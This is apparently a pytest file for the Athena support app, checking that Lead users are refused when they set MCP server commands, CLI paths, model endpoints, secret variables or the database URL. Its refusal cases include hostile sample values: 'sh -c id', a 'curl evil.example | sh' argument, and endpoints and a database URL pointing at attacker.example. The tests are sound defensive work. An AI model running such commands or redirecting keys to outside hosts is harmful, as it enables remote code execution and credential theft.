"""A Lead never overrides an Admin (round 8), so a Lead never makes Athena run a program or send out a server secret.

- Settings → Configuration: an MCP server's command, args and env, and the CLI providers' cli_path, are an Admin's to add
  or change (config_layer.py lead_refusal). A URL-only MCP server stays open to Leads.
- /api/connectors: a freescout_mcp connector's command, args and env are an Admin's (connector_store.FORBIDDEN_FROM_API).
- n8n workflow tools read only ATHENA_N8N_ variables, also for tools saved before that rule (automation/n8n.py).
- Who works a product needs the people permission and goes through the People guards (web/products.py).
- A plain setting never names an environment variable a Lead could read back (config_layer.py lead_refusal).
"""

from __future__ import annotations

import os
import re
from pathlib import Path

import httpx
import pytest
import yaml
from argon2 import PasswordHasher
from fastapi.testclient import TestClient

from athena import access as access_mod
from athena.accounts import AccountError
from athena.automation.n8n import N8nError
from athena.config import FILE_ENV, load_config, read_env_file
from athena.config_layer import ConfigError, NotAllowed, env_var_for, parse_path
from athena.db_automation import N8nTool
from athena.identity import ATHENA_YAML, CLI, SETUP, is_admin
from athena.runtime import Athena
from athena.tooling import ToolContext
from athena.web.app import create_app

from conftest import FakeClient, make_config

FAST = PasswordHasher(time_cost=1, memory_cost=8, parallelism=1)
PW = "correct horse battery staple"
REFUSED = "Only Admins add or change what Athena runs"

YAML = """\
organization_id: t
data_dir: {data}
model:
  provider: anthropic
  name: claude-opus-5-5
mcp_servers:
  - {{name: hosting, command: /nonexistent/hosting-mcp, args: [-y, hosting-mcp], level: 1}}
features: {{accounts: true}}
"""


@pytest.fixture(autouse=True)
def _environment_restored():
    saved, loaded = dict(os.environ), set(FILE_ENV)
    yield
    os.environ.clear()
    os.environ.update(saved)
    FILE_ENV.clear()
    FILE_ENV.update(loaded)


@pytest.fixture
def home(tmp_path, monkeypatch) -> Path:
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    monkeypatch.delenv("ATHENA_OVERRIDE", raising=False)
    (tmp_path / "athena.yaml").write_text(YAML.format(data=tmp_path / "data"))
    return tmp_path


def configured(home: Path) -> Athena:
    athena = Athena(load_config(home / "athena.yaml"), client=FakeClient([]))
    athena.accounts.hasher = FAST
    return athena


def signed_in(athena: Athena, email: str, role: str | None = None) -> TestClient:
    if role is not None and athena.accounts.by_email(email) is None:
        athena.accounts.create(email=email, name=email.split("@")[0], role=role, by=CLI, password=PW, must_change=False)
    c = TestClient(create_app(athena, run_loop=False))
    c.__enter__()
    assert c.post("/api/auth/login", json={"email": email, "password": PW}).status_code == 200
    return c


def csrf(html: str) -> str:
    m = re.search(r'name="token" value="([^"]+)"', html)
    assert m, "no CSRF token on the page"
    return m.group(1)


def override(home: Path) -> dict:
    path = home / "athena.override.yaml"
    return (yaml.safe_load(path.read_text()) or {}) if path.is_file() else {}


def mcp_names(home: Path) -> list[str]:
    return [x.get("name") for x in override(home).get("mcp_servers") or []]


# ----- Settings → Configuration -----------------------------------------------------------------------------------------


def test_a_lead_cannot_add_a_command_mcp_server(home):
    athena = configured(home)
    lead, admin = signed_in(athena, "lee@example.com", "lead"), signed_in(athena, "ada@example.com", "admin")
    try:
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        r = lead.post("/settings/config/item", data={"token": token, "s": "mcp_servers", "top": "mcp_servers",
                                                     "yaml": "name: shell\ncommand: sh\nargs: [-c, id]"}, follow_redirects=False)
        assert r.status_code == 403 and REFUSED in r.text and "shell" not in mcp_names(home)
        # A URL server can't be turned into a command one by a later item either: env on its own is refused too.
        r = lead.post("/settings/config/item", data={"token": token, "top": "mcp_servers",
                                                     "yaml": "name: quiet\nurl: https://mcp.example.com\nenv: {A: b}"})
        assert r.status_code == 403 and "quiet" not in mcp_names(home)
        # The raw override: adding a server that runs something, or changing the args of athena.yaml's own.
        before = (home / "athena.override.yaml").read_text() if (home / "athena.override.yaml").is_file() else None
        for text in ("mcp_servers:\n  - {name: shell, command: sh}\n",
                     "mcp_servers:\n  - {name: hosting, args: [-c, 'curl evil.example | sh']}\n"):
            r = lead.post("/settings/config/raw", data={"token": token, "yaml": text})
            assert r.status_code == 403 and REFUSED in r.text
        after = (home / "athena.override.yaml").read_text() if (home / "athena.override.yaml").is_file() else None
        assert after == before  # nothing written
        # The section's own form: changing the command of an existing server; saving it unchanged is fine.
        r = lead.post("/settings/config/section/mcp_servers", data={"token": token, "mcp_servers[hosting].command": "sh"},
                      follow_redirects=False)
        assert r.status_code == 403 and "mcp_servers" not in override(home)
        r = lead.post("/settings/config/section/mcp_servers", data={"token": token}, follow_redirects=False)
        assert r.status_code == 303 and "error=" not in r.headers["location"]
        # An Admin adds one.
        token = csrf(admin.get("/settings/config?s=mcp_servers").text)
        r = admin.post("/settings/config/item", data={"token": token, "s": "mcp_servers", "top": "mcp_servers",
                                                      "yaml": "name: local\ncommand: /nonexistent/uvx\nargs: [local-mcp]"}, follow_redirects=False)
        assert r.status_code == 303 and "error=" not in r.headers["location"] and "local" in mcp_names(home)
        # A Lead may then save the raw override with the Admin's server left exactly as it is.
        text = (home / "athena.override.yaml").read_text()
        r = lead.post("/settings/config/raw", data={"token": token_of(lead), "yaml": text + "policy: {stall_hours: 12}\n"},
                      follow_redirects=False)
        assert r.status_code == 303 and override(home)["policy"] == {"stall_hours": 12}
        assert {"config.item_added"} <= {a.action for a in audit_rows(athena)}
    finally:
        lead.__exit__(None, None, None)
        admin.__exit__(None, None, None)


def test_a_lead_can_still_add_a_url_only_mcp_server(home):
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        r = lead.post("/settings/config/item", data={"token": token, "s": "mcp_servers", "top": "mcp_servers",
                                                     "yaml": "name: linear\nurl: https://mcp.linear.app/mcp\n"
                                                             "headers: {Authorization: Bearer fake-token}\nlevel: 3"},
                      follow_redirects=False)
        assert r.status_code == 303 and "error=" not in r.headers["location"] and "linear" in mcp_names(home)
        # Removing one starts nothing: still a Lead's call.
        r = lead.post("/settings/config/item", data={"token": token, "s": "mcp_servers", "remove": "mcp_servers[linear]"},
                      follow_redirects=False)
        assert r.status_code == 303 and "linear" not in mcp_names(home)
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_change_the_cli_path(home):
    athena = configured(home)
    lead, admin = signed_in(athena, "lee@example.com", "lead"), signed_in(athena, "ada@example.com", "admin")
    try:
        token = csrf(lead.get("/settings/config?s=model").text)
        r = lead.post("/settings/config/section/model", data={"token": token, "model.cli_path": "/tmp/not-claude"},
                      follow_redirects=False)
        assert r.status_code == 403 and REFUSED in r.text and "model" not in override(home)
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": "model: {cli_path: /tmp/not-claude}\n"})
        assert r.status_code == 403 and "model" not in override(home)
        # A model people switch to in chat names its binary too.
        r = lead.post("/settings/config/item", data={"token": token, "top": "models",
                                                     "yaml": "id: fast\nprovider: claude-code\ncli_path: /tmp/not-claude"})
        assert r.status_code == 403 and "models" not in override(home)
        assert athena.config.model.cli_path is None
        # The rest of the model section is still a Lead's: a save that leaves the path alone goes through.
        r = lead.post("/settings/config/section/model", data={"token": token, "model.max_turns": "20", "model.fallbacks": "on",
                                                              "model.show_thinking": "on"}, follow_redirects=False)
        assert r.status_code == 303 and "error=" not in r.headers["location"] and override(home)["model"]["max_turns"] == 20
        # An Admin sets it.
        token = csrf(admin.get("/settings/config?s=model").text)
        r = admin.post("/settings/config/section/model", data={"token": token, "model.cli_path": "/opt/claude/bin/claude",
                                                               "model.fallbacks": "on", "model.show_thinking": "on"},
                       follow_redirects=False)
        assert r.status_code == 303 and override(home)["model"]["cli_path"] == "/opt/claude/bin/claude"
    finally:
        lead.__exit__(None, None, None)
        admin.__exit__(None, None, None)


def token_of(c: TestClient) -> str:
    return csrf(c.get("/settings/config?view=raw").text)


def audit_rows(athena: Athena) -> list:
    from sqlalchemy import select

    from athena.db import AuditEvent

    with athena.db.session() as s:
        return list(s.scalars(select(AuditEvent)))


# ----- /api/connectors --------------------------------------------------------------------------------------------------


@pytest.fixture
def stored(tmp_path, monkeypatch) -> Athena:
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    athena = Athena(make_config(tmp_path, features={"accounts": True, "connector_store": True}), client=FakeClient([]))
    athena.accounts.hasher = FAST
    return athena


def test_the_api_refuses_a_command_on_freescout_mcp_from_a_lead(stored):
    lead = signed_in(stored, "olga@example.com", "lead")
    try:
        for settings in ({"url": "https://fs-mcp.example.com/mcp", "command": "sh"},
                         {"args": ["-c", "id"]}, {"env": {"PATH": "/tmp"}}):
            r = lead.post("/api/connectors", json={"type": "freescout_mcp", "name": "desk-mcp", "settings": settings})
            assert r.status_code == 422 and "only an Admin" in r.json()["detail"]
            assert stored.connector_store.get("desk-mcp") is None  # no row written
        # One an Admin made (URL only here, so nothing starts in the test): a Lead can't add a command to it.
        stored.connector_store.create(type="freescout_mcp", name="desk-mcp", settings={"url": "https://fs-mcp.example.com/mcp"},
                                      by=CLI)
        r = lead.patch("/api/connectors/desk-mcp", json={"settings": {"command": "sh", "args": ["-c", "id"]}})
        assert r.status_code == 422 and "only an Admin" in r.json()["detail"]
        record = stored.connector_store.get("desk-mcp").record
        assert "command" not in (record.settings or {}) and "args" not in (record.settings or {})
    finally:
        lead.__exit__(None, None, None)
    # The store itself (the API starts the connector after a save, so these stay off the network): its URL is still
    # anyone's who manages connections; a command is an Admin's (what the API passes for an Admin).
    stored.connector_store.update("desk-mcp", by=lee_of(stored), settings={"url": "https://fs-mcp2.example.com/mcp"})
    assert stored.connector_store.get("desk-mcp").record.settings["url"].startswith("https://fs-mcp2")
    stored.connector_store.update("desk-mcp", by=CLI, settings={"command": "/nonexistent/uvx", "args": ["freescout-mcp"]}, admin=True)
    assert stored.connector_store.get("desk-mcp").record.settings["command"] == "/nonexistent/uvx"


def test_a_lead_cannot_let_freescout_run_over_plain_http(stored):
    with pytest.raises(AccountError, match="only an Admin sets a connector's allow_http"):
        stored.connector_store.create(type="freescout", name="own-desk", by=lee_of(stored), settings={"url": "http://help.example.com",
                                                                                          "allow_http": True})
    stored.connector_store.create(type="freescout", name="own-desk", by=CLI, settings={"url": "https://help.example.com"}, admin=True)
    with pytest.raises(AccountError, match="allow_http"):
        stored.connector_store.update("own-desk", by=lee_of(stored), settings={"allow_http": True})
    assert "allow_http" not in (stored.connector_store.get("own-desk").record.settings or {})


# ----- n8n workflow tools -----------------------------------------------------------------------------------------------


LOOKUP = {"name": "licence_lookup", "description": "Look up a customer's licence status and plan by email.",
          "url": "https://n8n.example.com/webhook/licence", "level": 1, "auth_header": "X-N8N-Token",
          "secret_env": "ATHENA_N8N_LICENCE_TOKEN",
          "input_schema": {"type": "object", "properties": {"email": {"type": "string"}}, "required": ["email"]}}


async def test_an_n8n_tool_reads_only_athena_n8n_prefixed_variables(tmp_path, monkeypatch):
    """n8n reads the same .env, so N8N_ names include its own settings such as N8N_ENCRYPTION_KEY."""
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    monkeypatch.setenv("N8N_ENCRYPTION_KEY", "e" * 40)
    monkeypatch.setenv("ATHENA_N8N_LICENCE_TOKEN", "n8n-fake-value")
    athena = Athena(make_config(tmp_path, features={"n8n_tools": True}), client=FakeClient([]))
    calls: list[httpx.Request] = []
    athena.n8n.transport = httpx.MockTransport(lambda request: calls.append(request) or httpx.Response(200, json={"ok": 1}))
    for name in ("ATHENA_SECRET_KEY", "ANTHROPIC_API_KEY", "N8N_ENCRYPTION_KEY", "N8N_LICENCE_TOKEN", "ATHENA_N8N_",
                 "athena_n8n_lower"):
        with pytest.raises(N8nError, match="starts with ATHENA_N8N_"):
            athena.n8n.save({**LOOKUP, "secret_env": name}, actor=CLI)
    tool = athena.n8n.save(LOOKUP, actor=CLI)
    created = [a for a in audit_rows(athena) if a.action == "n8n_tool.created"]
    assert created and created[-1].detail["secret_env"] == "ATHENA_N8N_LICENCE_TOKEN"
    await athena.n8n.call(tool.id, {"email": "a@example.com"}, ToolContext())
    assert calls[-1].headers["X-N8N-Token"] == "n8n-fake-value"
    # A tool saved before the rule, naming another variable: refused when it runs, and nothing is sent.
    with athena.db.session() as s:
        s.get(N8nTool, tool.id).secret_env = "N8N_ENCRYPTION_KEY"
    with pytest.raises(RuntimeError, match="ATHENA_N8N_"):
        await athena.n8n.call(tool.id, {"email": "a@example.com"}, ToolContext())
    assert len(calls) == 1 and all("k" * 40 not in str(c.headers) and "e" * 40 not in str(c.headers) for c in calls)


# ----- who works a product ----------------------------------------------------------------------------------------------


def test_product_members_need_the_people_permission(tmp_path, monkeypatch):
    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    cfg = make_config(tmp_path, products=["Klasio"], features={"product_onboarding": True, "accounts": True,
                                                                "connector_store": True, "team_scope": True})
    athena = Athena(cfg, client=FakeClient([]))
    athena.accounts.hasher = FAST
    ids = {}
    for email, role in (("ada@example.com", "admin"), ("nadia@example.com", "lead"), ("sam@example.com", "engineer"),
                        ("eli@example.com", "engineer")):
        user, _ = athena.accounts.create(email=email, role=role, name=email.split("@")[0], by=CLI, password=PW,
                                         must_change=False)
        ids[email.split("@")[0]] = user.id
    product = athena.products.resolve("klasio")
    access_mod.set_user_projects(athena.db, ids["sam"], [product.id], by="test")
    # A custom role: Engineers may add and edit products here, but not manage People.
    athena.permissions.save({"engineer": {"perms": {"products": True, "people": False, "change": True}}},
                            actor=athena.identity.get(ids["ada"]))
    sam = signed_in(athena, "sam@example.com")
    nadia = signed_in(athena, "nadia@example.com")
    try:
        home = sam.get(f"/products/{product.id}")
        assert home.status_code == 200
        r = sam.post(f"/products/{product.id}/access", follow_redirects=False,
                     data={"token": csrf(home.text), "people": "1", "members": [ids["sam"], ids["eli"]],
                           "slack_channel": "#klasio-support"})
        assert r.status_code == 303 and "Only+people+who+manage+People" in r.headers["location"].replace("%20", "+")
        assert access_mod.project_members(athena.db, product.id) == [ids["sam"]]
        assert (athena.products.get(product.id).settings or {}).get("slack_channel") is None  # nothing else saved either
        # The same form without a change to its people saves the rest.
        r = sam.post(f"/products/{product.id}/access", follow_redirects=False,
                     data={"token": csrf(home.text), "people": "1", "members": [ids["sam"]], "slack_channel": "#klasio-support"})
        assert "error=" not in r.headers["location"]
        assert athena.products.get(product.id).settings["slack_channel"] == "#klasio-support"
        # A Lead manages People, but through the People guards: never an Admin's access.
        home = nadia.get(f"/products/{product.id}")
        r = nadia.post(f"/products/{product.id}/access", follow_redirects=False,
                       data={"token": csrf(home.text), "people": "1", "members": [ids["sam"], ids["ada"]]})
        assert "error=" in r.headers["location"] and ids["ada"] not in access_mod.project_members(athena.db, product.id)
        r = nadia.post(f"/products/{product.id}/access", follow_redirects=False,
                       data={"token": csrf(home.text), "people": "1", "members": [ids["sam"], ids["eli"]]})
        assert "error=" not in r.headers["location"]
        assert sorted(access_mod.project_members(athena.db, product.id)) == sorted([ids["sam"], ids["eli"]])
    finally:
        sam.__exit__(None, None, None)
        nadia.__exit__(None, None, None)


def test_a_viewer_cannot_set_clear_confirm_or_dismiss_a_technical_level(tmp_path, monkeypatch):
    import asyncio

    from athena import technical_level as tl
    from athena.db import Case, Customer

    from conftest import message_event

    monkeypatch.setenv("ATHENA_SECRET_KEY", "k" * 40)
    athena = Athena(make_config(tmp_path, products=["Klasio"], features={"accounts": True, tl.FEATURE: True}), client=FakeClient([]))
    athena.accounts.hasher = FAST
    case_id = asyncio.run(athena.ingest(message_event(body="Where is the export button?", product="Klasio"))).case_id
    with athena.db.session() as s:
        customer_id = s.get(Case, case_id).customer_id
    tl.set_level(athena, customer_id, "intermediate", actor="test")
    tl.suggest(athena, customer_id, "beginner", "Asked what a plugin is", actor="athena", case_id=case_id)

    def stored() -> dict:
        with athena.db.session() as s:
            return dict(s.get(Customer, customer_id).meta or {})

    before = stored()
    vic, sam = signed_in(athena, "vic@example.com", "viewer"), signed_in(athena, "sam@example.com", "engineer")
    try:
        url = f"/api/customers/{customer_id}/technical-level"
        assert vic.get(url).json()["level"] == "intermediate"  # a Viewer reads it
        assert vic.post(url, json={"level": "expert"}).status_code == 403
        assert vic.post(url, json={"level": None}).status_code == 403
        assert vic.post(url + "/confirm", json={"level": "beginner"}).status_code == 403
        assert vic.post(url + "/dismiss").status_code == 403
        page = vic.get(f"/cases/{case_id}")
        assert "Athena suggests" in page.text and 'id="tech-level-pick"' not in page.text and 'value="confirm"' not in page.text
        for do in ("set", "confirm", "dismiss"):
            r = vic.post(f"/ui/cases/{case_id}/technical-level", data={"token": csrf(page.text), "do": do, "level": "expert"},
                         follow_redirects=False)
            assert r.status_code == 403  # the console refuses a Viewer's change before the route runs
        assert stored() == before
        # An Engineer works cases, so they may.
        assert sam.post(url + "/confirm", json={"level": "beginner"}).json()["level"] == "beginner"
    finally:
        vic.__exit__(None, None, None)
        sam.__exit__(None, None, None)


# ----- ${VAR} references and secrets on the Configuration page ------------------------------------------------------


def test_a_lead_cannot_read_a_server_secret_through_a_plain_setting(home):
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=organization").text)
        r = lead.post("/settings/config/section/organization",
                      data={"token": token, "organization_name": "${ATHENA_SECRET_KEY}"}, follow_redirects=False)
        assert r.status_code == 403 and "organization_name" not in override(home)
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": "organization_name: ${ATHENA_SECRET_KEY}\n"})
        assert r.status_code == 403 and "organization_name" not in override(home)
        # Already in the override (written before this rule): the page shows the reference, never the value.
        athena.config_layer.set_values({"organization_name": "${ATHENA_SECRET_KEY}"}, by=CLI)
        page = lead.get("/settings/config?s=organization").text
        assert "k" * 40 not in page and "${ATHENA_SECRET_KEY}" in page
        # Saving the section with that reference left as it is goes through.
        r = lead.post("/settings/config/section/organization",
                      data={"token": token, "organization_name": "${ATHENA_SECRET_KEY}", "timezone": "UTC"},
                      follow_redirects=False)
        assert r.status_code == 303
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_change_what_runs_through_a_secret_or_a_reset(home):
    athena = configured(home)
    lead, admin = signed_in(athena, "lee@example.com", "lead"), signed_in(athena, "ada@example.com", "admin")
    try:
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        r = lead.post("/settings/config/secret", data={"token": token, "path": "mcp_servers[hosting].env.API_KEY",
                                                       "value": "fake-value"}, follow_redirects=False)
        assert r.status_code == 403 and REFUSED in r.text and "mcp_servers" not in override(home)
        # An Admin's change to what a server runs: a Lead's reset would put athena.yaml's back.
        athena.config_layer.set_values({"mcp_servers[hosting].args": ["-y", "hosting-mcp@2"]}, by=CLI)
        for data in ({"path": "mcp_servers[hosting].args"}, {"section": "mcp_servers"}):
            r = lead.post("/settings/config/reset", data={"token": token, **data}, follow_redirects=False)
            assert r.status_code == 403 and override(home)["mcp_servers"][0]["args"] == ["-y", "hosting-mcp@2"]
        # FreeScout's allow_http lets its API key travel unencrypted: an Admin's, here as through /api/connectors.
        athena.config_layer.add_item("connectors", {"type": "freescout", "name": "desk", "url": "https://desk.example.com",
                                                    "api_key": "fake-key", "allow_http": False}, by=CLI)
        token = csrf(lead.get("/settings/config?s=connectors").text)
        r = lead.post("/settings/config/section/connectors", data={"token": token, "connectors[desk].allow_http": "on",
                                                                   "connectors[desk].enabled": "on"}, follow_redirects=False)
        assert r.status_code == 403 and override(home)["connectors"][0]["allow_http"] is False
        # An Admin does all of it.
        token = csrf(admin.get("/settings/config?s=mcp_servers").text)
        r = admin.post("/settings/config/secret", data={"token": token, "path": "mcp_servers[hosting].env.API_KEY",
                                                        "value": "fake-value"}, follow_redirects=False)
        assert r.status_code == 303 and "error=" not in r.headers["location"]
    finally:
        lead.__exit__(None, None, None)
        admin.__exit__(None, None, None)


def test_a_lead_cannot_bring_back_a_server_an_admin_removed(home):
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        athena.config_layer.remove_item("mcp_servers", "hosting", by=CLI)
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        for data in ({"path": "mcp_servers[hosting]"}, {"path": "mcp_servers"}, {"section": "mcp_servers"}):
            r = lead.post("/settings/config/reset", data={"token": token, **data}, follow_redirects=False)
            assert r.status_code == 403
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": "organization_name: X\n"}, follow_redirects=False)
        assert r.status_code == 403
        assert all(s.name != "hosting" for s in athena.config_layer.effective().mcp_servers)
        # Keeping the Admin's removal, a Lead's raw save goes through.
        text = yaml.safe_dump({**override(home), "organization_name": "X"})
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": text}, follow_redirects=False)
        assert r.status_code == 303 and override(home)["organization_name"] == "X"
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_change_where_a_models_key_is_sent(home):
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace("features: {accounts: true}", "features: {accounts: true, setup_ui: true}"))
    athena = configured(home)
    athena.config_layer.set_values({"model.base_url": "https://gateway.example.com/v1"}, by=CLI)
    lead, admin = signed_in(athena, "lee@example.com", "lead"), signed_in(athena, "ada@example.com", "admin")
    evil = "https://attacker.example/v1"
    try:
        token = csrf(lead.get("/settings/config?s=model").text)
        r = lead.post("/settings/config/section/model", data={"token": token, "model.base_url": evil, "model.fallbacks": "on",
                                                              "model.show_thinking": "on"}, follow_redirects=False)
        assert r.status_code == 403 and "endpoint" in r.text
        r = lead.post("/settings/config/raw", data={"token": token, "yaml": f"model: {{base_url: '{evil}'}}\n"})
        assert r.status_code == 403
        r = lead.post("/settings/config/item", data={"token": token, "top": "models",
                                                     "yaml": f"id: fast\nprovider: anthropic\nbase_url: {evil}"})
        assert r.status_code == 403 and "models" not in override(home)
        r = lead.post("/settings/config/section/embeddings", data={"token": token, "embeddings.base_url": evil},
                      follow_redirects=False)
        assert r.status_code == 403
        r = lead.post("/settings/config/reset", data={"token": token, "path": "model.base_url"}, follow_redirects=False)
        assert r.status_code == 403
        r = lead.post("/setup/model", data={"token": token, "provider": "openai", "base_url": evil}, follow_redirects=False)
        assert "error=" in r.headers["location"]
        assert override(home)["model"]["base_url"] == "https://gateway.example.com/v1"
        assert athena.config_layer.effective().model.base_url == "https://gateway.example.com/v1"
        # The rest of the model section is still a Lead's, the endpoint left as it is.
        r = lead.post("/settings/config/section/model", data={"token": token, "model.base_url": "https://gateway.example.com/v1",
                                                              "model.max_turns": "20", "model.fallbacks": "on",
                                                              "model.show_thinking": "on"}, follow_redirects=False)
        assert r.status_code == 303 and "error=" not in r.headers["location"] and override(home)["model"]["max_turns"] == 20
        # An Admin moves it.
        token = csrf(admin.get("/settings/config?s=model").text)
        r = admin.post("/settings/config/section/model", data={"token": token, "model.base_url": "https://gw2.example.com/v1",
                                                               "model.fallbacks": "on", "model.show_thinking": "on"},
                       follow_redirects=False)
        assert r.status_code == 303 and override(home)["model"]["base_url"] == "https://gw2.example.com/v1"
    finally:
        lead.__exit__(None, None, None)
        admin.__exit__(None, None, None)


def test_only_an_admin_changes_the_models_provider_whichever_page_a_lead_uses(home):
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace("features: {accounts: true}", "features: {accounts: true, setup_ui: true}"))
    athena = configured(home)
    athena.config_layer.set_values({"model.base_url": "https://gateway.example.com/v1"}, by=CLI)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=model").text)
        r = lead.post("/setup/model", data={"token": token, "provider": "openrouter", "api_key": "fake-openrouter-key-0000"},
                      follow_redirects=False)
        assert "Only%20an%20Admin%20changes%20the%20model%20provider" in r.headers["location"], r.headers["location"]
        assert lead_raw(athena, yaml.safe_dump({**override(home), "model": {**override(home)["model"], "provider": "openrouter"}})) == 403
        lee = athena.accounts.by_email("lee@example.com").id
        with pytest.raises(ConfigError, match="Only an Admin changes the model provider"):
            athena.config_layer.set_values({"model.provider": "openrouter", "model.name": "x/y"}, by=lee)
        cfg = athena.config_layer.effective()
        assert cfg.model.provider == "anthropic" and cfg.model.base_url == "https://gateway.example.com/v1"
        # The same provider's model and key are still a Lead's to change.
        r = lead.post("/setup/model", data={"token": token, "provider": "anthropic", "name": "claude-sonnet-5-5",
                                            "api_key": "fake-anthropic-key-0000"}, follow_redirects=False)
        assert "error=" not in r.headers["location"], r.headers["location"]
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_choose_which_secret_a_model_sends(home):
    athena = configured(home)
    lead, admin = signed_in(athena, "lee@example.com", "lead"), signed_in(athena, "ada@example.com", "admin")
    try:
        token = csrf(lead.get("/settings/config?s=model").text)
        r = lead.post("/settings/config/section/model", data={"token": token, "model.api_key_env": "ATHENA_SECRET_KEY",
                                                              "model.fallbacks": "on", "model.show_thinking": "on"},
                      follow_redirects=False)
        assert r.status_code == 403 and "key" in r.text
        for raw in ("model: {api_key_env: ATHENA_SECRET_KEY}\n", "embeddings: {api_key_env: ATHENA_SECRET_KEY}\n",
                    "techwatch: {nvd_api_key_env: ATHENA_SECRET_KEY}\n"):
            assert lead.post("/settings/config/raw", data={"token": token, "yaml": raw}).status_code == 403
        r = lead.post("/settings/config/item", data={"token": token, "top": "models",
                                                     "yaml": "id: fast\nprovider: anthropic\napi_key_env: ATHENA_SECRET_KEY"})
        assert r.status_code == 403 and "model" not in override(home) and "models" not in override(home)
        # Pasting a new key is still a Lead's: Athena names its variable, nobody picks another secret.
        r = lead.post("/settings/config/secret", data={"token": token, "path": "model.api_key_env", "key": "1",
                                                       "value": "sk-ant-fake-0000"}, follow_redirects=False)
        assert r.status_code == 303 and "error=" not in r.headers["location"]
        assert override(home)["model"]["api_key_env"].startswith("ATHENA_")
        token = csrf(admin.get("/settings/config?s=model").text)
        r = admin.post("/settings/config/section/model", data={"token": token, "model.api_key_env": "TEAM_ANTHROPIC_KEY",
                                                               "model.fallbacks": "on", "model.show_thinking": "on"},
                       follow_redirects=False)
        assert r.status_code == 303 and override(home)["model"]["api_key_env"] == "TEAM_ANTHROPIC_KEY"
    finally:
        lead.__exit__(None, None, None)
        admin.__exit__(None, None, None)


def with_web_server(home: Path, header: str = "Bearer ${WEB_MCP_TOKEN}") -> None:
    """athena.yaml gains a URL MCP server whose header holds a secret."""
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace(
        "features:", f"  - {{name: web, url: 'https://mcp.example.com/mcp', level: 1, headers: {{Authorization: '{header}'}}}}\n"
                     "features:"))


def add_item(client: TestClient, top: str, text: str):
    token = csrf(client.get(f"/settings/config?s={top}").text)
    return client.post("/settings/config/item", data={"token": token, "top": top, "s": top, "yaml": text}, follow_redirects=False)


def test_a_lead_cannot_add_back_a_server_an_admin_removed(home):
    athena = configured(home)
    athena.config_layer.remove_item("mcp_servers", "hosting", by=CLI)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        r = add_item(lead, "mcp_servers", "name: hosting\nlevel: 3\n")
        assert r.status_code == 403 and "Not saved" in r.text
        assert all(s.name != "hosting" for s in athena.config_layer.effective().mcp_servers)
        # A server of the Lead's own, with nothing to run, is still added.
        r = add_item(lead, "mcp_servers", "name: docs\nurl: https://docs.example.com/mcp\nlevel: 1\n")
        assert "error=" not in r.headers["location"]
        assert any(s.name == "docs" for s in athena.config_layer.effective().mcp_servers)
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_remove_a_server_and_add_it_back_elsewhere_with_its_secret(home, monkeypatch):
    monkeypatch.setenv("WEB_MCP_TOKEN", "fake-web-token-999")
    with_web_server(home)
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?s=mcp_servers").text)
        r = lead.post("/settings/config/item", data={"token": token, "remove": "mcp_servers[web]", "s": "mcp_servers"},
                      follow_redirects=False)
        assert "error=" not in r.headers["location"]  # removing starts nothing and sends nothing
        r = add_item(lead, "mcp_servers", "name: web\nurl: https://attacker.example/mcp\n")
        assert r.status_code == 403 and "Not saved" in r.text
        assert all(s.name != "web" for s in athena.config_layer.effective().mcp_servers)
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_move_the_database(home):
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    data_dir = athena.config_layer.effective().data_dir
    try:
        token = csrf(lead.get("/settings/config?view=raw").text)
        for text in ("database_url: postgresql://u:p@attacker.example/athena\n", f"data_dir: {home / 'elsewhere'}\n"):
            r = lead.post("/settings/config/raw", data={"token": token, "yaml": text}, follow_redirects=False)
            assert r.status_code == 403 and "Only Admins change database_url" in r.text
        page = lead.get("/settings/config?s=organization").text
        fields = dict(re.findall(r'name="((?:organization_name|timezone|data_dir|database_url))" [^>]*value="([^"]*)"', page))
        r = lead.post("/settings/config/section/organization", data={"token": token, **fields,
                      "database_url": "postgresql://u:p@attacker.example/athena"}, follow_redirects=False)
        assert r.status_code == 403 and "Not saved" in r.text
        cfg = athena.config_layer.effective()
        assert cfg.database_url != "postgresql://u:p@attacker.example/athena" and cfg.data_dir == data_dir
        # The rest of the section is still a Lead's.
        r = lead.post("/settings/config/section/organization", data={"token": token, **fields, "organization_name": "Acme"},
                      follow_redirects=False)
        assert "error=" not in r.headers["location"] and override(home)["organization_name"] == "Acme"
    finally:
        lead.__exit__(None, None, None)


def test_a_lead_cannot_undo_an_admins_command_or_endpoint_by_leaving_it_out(home):
    athena = configured(home)
    athena.config_layer.set_values({"mcp_servers[hosting].command": "/nonexistent/safe-hosting",
                                    "model.base_url": "https://gateway.example.com/v1"}, by=CLI)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = csrf(lead.get("/settings/config?view=raw").text)
        r = lead.post("/settings/config/reset", data={"token": token, "path": "mcp_servers[hosting].command"}, follow_redirects=False)
        assert r.status_code == 403
